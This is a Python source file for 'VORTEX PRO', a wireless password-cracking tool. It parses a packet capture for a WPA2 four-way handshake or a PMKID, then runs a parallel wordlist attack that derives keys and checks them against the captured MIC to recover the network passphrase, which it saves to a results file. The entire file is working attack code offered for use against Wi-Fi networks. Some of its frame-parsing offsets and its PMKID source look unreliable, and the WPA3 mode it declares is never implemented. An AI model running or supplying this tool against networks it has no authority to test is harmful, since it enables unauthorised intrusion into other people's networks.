import os
import sys
import hmac
import hashlib
import binascii
import logging
from multiprocessing import Pool, cpu_count

# Suppress Scapy warnings
logging.getLogger("scapy.runtime").setLevel(logging.ERROR)

from scapy.all import rdpcap, EAPOL, Dot11, Dot11Beacon, Dot11Auth, Dot11Elt, Raw
from cryptography.hazmat.primitives.hashes import SHA1, SHA256
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
from cryptography.hazmat.backends import default_backend
from rich.console import Console
from rich.progress import Progress, SpinnerColumn, TextColumn, BarColumn, TaskProgressColumn, TimeRemainingColumn
from rich.panel import Panel
from rich.prompt import Prompt

console = Console()

class HandshakeType:
    WPA2 = "WPA2 (4-Way)"
    WPA3 = "WPA3 (SAE)"
    PMKID = "PMKID (Clientless)"

class HandshakeData:
    def __init__(self):
        self.type = None
        self.ssid = "Unknown"
        self.bssid = None
        self.client_mac = None
        self.anonce = None
        self.snonce = None
        self.eapol_frame = b""
        self.mic = ""
        self.pmkid = None

def derive_pmk(password, ssid):
    kdf = PBKDF2HMAC(algorithm=SHA1(), length=32, salt=ssid.encode(), iterations=4096, backend=default_backend())
    return kdf.derive(password.encode())

def verify_password(args):
    password, handshake = args
    try:
        if handshake.type == HandshakeType.PMKID:
            pmk = derive_pmk(password, handshake.ssid)
            data = b"PMK Name" + binascii.unhexlify(handshake.bssid.replace(':','')) + binascii.unhexlify(handshake.client_mac.replace(':',''))
            calc_pmkid = hmac.new(pmk, data, hashlib.sha1).digest()[:16]
            if binascii.hexlify(calc_pmkid).decode() == handshake.pmkid:
                return password

        elif handshake.type == HandshakeType.WPA2:
            pmk = derive_pmk(password, handshake.ssid)
            ap_mac = binascii.unhexlify(handshake.bssid.replace(':',''))
            cl_mac = binascii.unhexlify(handshake.client_mac.replace(':',''))
            macs = min(ap_mac, cl_mac) + max(ap_mac, cl_mac)
            nonces = min(handshake.anonce, handshake.snonce) + max(handshake.anonce, handshake.snonce)
            res = b""
            for i in range(4):
                res += hmac.new(pmk, b"Pairwise key expansion\x00" + macs + nonces + bytes([i]), hashlib.sha1).digest()
            kck = res[:16]
            calc_mic = hmac.new(kck, handshake.eapol_frame, hashlib.sha1).digest()[:16]
            if binascii.hexlify(calc_mic).decode() == handshake.mic:
                return password
    except:
        pass
    return None

def find_eapol_in_pkt(pkt):
    """Deep search for EAPOL layer in a packet."""
    if pkt.haslayer(EAPOL):
        return pkt.getlayer(EAPOL)
    # Search for EAPOL EtherType (0x888e) in Raw payloads
    if pkt.haslayer(Raw):
        load = pkt[Raw].load
        if b'\x88\x8e' in load:
            # Attempt to parse EAPOL from the signature offset
            idx = load.find(b'\x88\x8e')
            return EAPOL(load[idx+2:])
    return None

def extract_handshake(pcap_file):
    data = HandshakeData()
    try:
        packets = rdpcap(pcap_file)
    except Exception as e:
        console.print(f"[red]Error: {e}[/red]")
        return None

    # SSID Scan
    for pkt in packets:
        if pkt.haslayer(Dot11Beacon):
            data.ssid = pkt.info.decode(errors='ignore')
            data.bssid = pkt.addr3
            if pkt.haslayer(Dot11Elt) and pkt.getlayer(Dot11Elt, ID=48):
                rsn = pkt.getlayer(Dot11Elt, ID=48).info
                if len(rsn) >= 38:
                    data.pmkid = binascii.hexlify(rsn[-16:]).decode()
                    data.type = HandshakeType.PMKID
                    data.client_mac = "00:00:00:00:00:00"
                    return data

    # Handshake Scan
    eapol_frames = []
    for pkt in packets:
        e = find_eapol_in_pkt(pkt)
        if e:
            # Store the EAPOL layer and the parent packet for MAC info
            eapol_frames.append((e, pkt))

    if len(eapol_frames) >= 2:
        for i in range(len(eapol_frames)-1):
            (e1, p1), (e2, p2) = eapol_frames[i], eapol_frames[i+1]
            try:
                # EAPOL Key Descriptor is in the payload of the EAPOL layer
                # Scapy's EAPOL layer has: version, type, len. payload is the Key Descriptor.
                pay1, pay2 = bytes(e1.payload), bytes(e2.payload)
                
                # Check for Frame 2 signature (MIC present, usually 95 bytes)
                if len(pay2) >= 93:
                    data.type = HandshakeType.WPA2
                    data.anonce = pay1[13:45]
                    data.snonce = pay2[13:45]
                    data.bssid = p2.addr1 if hasattr(p2, 'addr1') else data.bssid
                    data.client_mac = p2.addr2 if hasattr(p2, 'addr2') else "00:00:00:00:00:00"
                    data.mic = binascii.hexlify(pay2[77:93]).decode()
                    data.eapol_frame = bytes(e2) # The MIC is calculated on the WHOLE EAPOL frame
                    # Zero out MIC for verification
                    data.eapol_frame = data.eapol_frame[:81] + b'\x00'*16 + data.eapol_frame[97:]
                    return data
            except:
                continue

    return None

def main():
    console.clear()
    console.print(Panel.fit(
        "[bold cyan]VORTEX PRO[/bold cyan]\n[dim]Professional Handshake Decryption Suite[/dim]", 
        border_style="bright_magenta"
    ))

    cap_file = Prompt.ask("[bold white]Signal Capture File (.pcap)[/bold white]")
    wordlist = Prompt.ask("[bold white]Wordlist File (.txt)[/bold white]")

    if not os.path.exists(cap_file) or not os.path.exists(wordlist):
        console.print("[red]Error: Files not found.[/red]")
        return

    with console.status("[bold green]Deep Scanning Capture...") as status:
        handshake = extract_handshake(cap_file)
        if not handshake or not handshake.type:
            console.print("[red]✘ No exploitable handshake or PMKID found.[/red]")
            return
        
        console.print(f"[green]✔[/green] Attack Vector Found: [bold yellow]{handshake.type}[/bold yellow]")
        console.print(f"[green]✔[/green] Target Network  : [bold white]{handshake.ssid}[/bold white]")

    with open(wordlist, 'r', errors='ignore') as f:
        passwords = [line.strip() for line in f if line.strip()]

    console.print(f"[blue]Deploying {cpu_count()} parallel workers...[/blue]")
    found = None
    with Progress(SpinnerColumn(), TextColumn("[progress.description]{task.description}"), BarColumn(bar_width=40, style="magenta"), TaskProgressColumn(), TimeRemainingColumn(), console=console) as progress:
        task = progress.add_task(f"[cyan]Cracking...", total=len(passwords))
        with Pool(cpu_count()) as pool:
            for res in pool.imap_unordered(verify_password, [(p, handshake) for p in passwords]):
                progress.update(task, advance=1)
                if res:
                    found = res
                    pool.terminate()
                    break

    if found:
        console.print(f"\n[bold green]★ SIGNAL DECRYPTED![/bold green]\n[bold white]RECOVERED KEY: {found}[/bold white]")
        if not os.path.exists("results"): os.makedirs("results")
        with open(f"results/{handshake.ssid}.txt", "w") as f:
            f.write(f"VORTEX PRO RESULT\nSSID: {handshake.ssid}\nKEY: {found}")
    else:
        console.print("\n[bold red]Attack failed. Password not in wordlist.[/bold red]")

if __name__ == "__main__":
    main()
